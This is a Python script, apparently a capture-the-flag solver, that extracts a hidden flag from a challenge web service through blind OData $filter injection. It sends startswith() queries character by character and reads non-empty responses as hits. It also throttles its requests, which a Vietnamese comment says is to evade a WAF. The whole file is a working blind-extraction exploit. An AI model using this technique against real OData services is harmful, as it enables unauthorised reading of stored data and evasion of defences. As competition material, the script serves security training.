import requests
import string
import time
import xml.etree.ElementTree as ET
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

BASE_URL = "https://x6fhwy3ubhnijt33nmbp7gj2zk-8080-dinodata.challenge.cscg.live"
CHARSET = string.ascii_letters + string.digits + "_{}-!@#$%"

# Cấu hình tự động kết nối lại (Retry) nếu server cắt kết nối
session = requests.Session()
retries = Retry(total=5, backoff_factor=1, status_forcelist=[500, 502, 503, 504])
session.mount('https://', HTTPAdapter(max_retries=retries))
session.mount('http://', HTTPAdapter(max_retries=retries))

def blind_extract():
    valid_endpoint = "Scientist"
    valid_prop = "Content"
    is_collection = True

    print(f"[*] Bắt đầu quá trình Blind Extraction...")
    
    # Kế thừa kết quả bạn đã chạy được để chạy tiếp luôn cho nhanh
    flag = "dach2026{" 
    print(f"[+] Flag: {flag}", end="", flush=True)
    
    while True:
        char_found = False
        for c in CHARSET:
            test_flag = flag + c
            
            # Sử dụng params để thư viện requests tự động URL Encode an toàn
            if is_collection:
                params = {"$filter": f"Notes/any(n: startswith(n/{valid_prop}, '{test_flag}'))"}
            else:
                params = {"$filter": f"startswith(Notes/{valid_prop}, '{test_flag}')"}
                
            try:
                # Gửi request với delay 0.1s để không bị WAF khóa
                time.sleep(0.1) 
                res = session.get(f"{BASE_URL}/odata/{valid_endpoint}", params=params, timeout=10)
                
                if res.status_code == 200 and len(res.json().get('value',[])) > 0:
                    flag = test_flag
                    print(c, end="", flush=True)
                    char_found = True
                    break  # Tìm thấy thì thoát vòng lặp charset, đi tìm ký tự tiếp theo
                    
            except requests.exceptions.RequestException as e:
                print(f"\n[!] Bị ngắt kết nối khi thử '{c}'. Đang thử lại...")
                time.sleep(2) # Đợi 2 giây cho server bình tĩnh lại
                
        if not char_found:
            print("\n\n[-] Dừng lại vì không tìm thấy ký tự tiếp theo. Có thể đã hết flag hoặc chứa ký tự đặc biệt.")
            break
            
        if flag.endswith("}"):
            print("\n\nDone! Flag:", flag)
            break

if __name__ == "__main__":
    blind_extract()